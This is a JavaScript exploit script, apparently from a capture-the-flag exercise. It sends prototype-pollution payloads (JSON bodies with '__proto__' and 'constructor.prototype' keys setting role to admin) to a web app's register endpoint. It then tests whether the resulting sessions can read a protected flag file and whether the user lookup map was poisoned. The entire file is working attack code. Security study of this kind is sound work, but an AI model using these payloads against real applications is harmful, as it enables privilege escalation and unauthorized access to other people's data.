import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, 'TEXT'])[1];
const sidOf = r => (r.headers?.['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];

// RAW JSON — object literals with __proto__: are silently dropped by JSON.stringify
const raw = (s) => ({ method: 'POST', headers: { 'Content-Type': 'application/json' }, body: s });
const rnd = () => Math.random().toString(36).slice(2, 7);

async function check(tag, sid) {
  const me = await req('/api/me', { sid });
  const cos = await req(`/cos/${B}/flag-part2.txt`, { sid });
  console.log(`     me=${me.status} ${me.text.replace(/\s+/g, '')}  cos=${cos.status} ${code(cos.text)}`);
  return { me: me.status, cos: cos.status, body: me.text };
}

async function oracle(tag) {
  const a = await req('/api/me', { sid: '__proto__' });
  const b = await req(`/cos/${B}/flag-part2.txt`, { sid: '__proto__' });
  const c = await req(`/cos/${B}/flag-part2.txt`, { sid: 'constructor' });
  console.log(`  [oracle ${tag}] me(__proto__)=${a.status} ${a.text.replace(/\s+/g, '')} cos(__proto__)=${b.status} ${code(b.text)} cos(constructor)=${c.status} ${code(c.text)}`);
}

await oracle('baseline');

const u = 'raw' + rnd();
const tests = [
  ['proto-role', `{"username":"${u}r1","password":"p","__proto__":{"role":"admin"}}`],
  ['proto-full-user', `{"username":"${u}r2","password":"p","__proto__":{"username":"admin","password":"p","role":"admin"}}`],
  ['ctor-proto', `{"username":"${u}r3","password":"p","constructor":{"prototype":{"role":"admin"}}}`],
  ['nested-proto', `{"username":"${u}r4","password":"p","profile":{"__proto__":{"role":"admin"}}}`],
  ['proto-own-role', `{"username":"${u}r5","password":"p","__proto__":{"role":"admin"},"role":"admin"}`],
  ['proto-array', `{"username":"${u}r6","password":"p","__proto__":[{"role":"admin"}]}`],
  ['proto-string', `{"username":"${u}r7","password":"p","__proto__":"admin"}`],
];

for (const [tag, body] of tests) {
  const r = await req('/api/register', raw(body));
  const sid = sidOf(r);
  const echo = body.includes('__proto__') ? 'body-has-__proto__' : '';
  console.log(`\n-- ${tag} ${echo}: ${r.status} ${r.text.replace(/\s+/g, ' ').slice(0, 60)}`);
  if (sid) await check(tag, sid); else console.log('     (no sid)');
  await oracle(tag);
}

// ---- did users/master-map prototype get poisoned? probe lookups ----
console.log('\n=== username-lookup oracle (poisoned map proof) ===');
for (const name of ['role', 'password', 'username', 'admin', 'toString', 'valueOf', 'hasOwnProperty', 'isPrototypeOf', 'length', 'name', 'call', 'apply']) {
  const r = await req('/api/login', raw(`{"username":"${name}","password":"x"}`));
  const r2 = await req('/api/register', raw(`{"username":"${name}","password":"x"}`));
  console.log(`  ${name.padEnd(18)} login=${r.status} register=${r2.status} ${r2.text.replace(/\s+/g, ' ').slice(0, 40)}`);
}
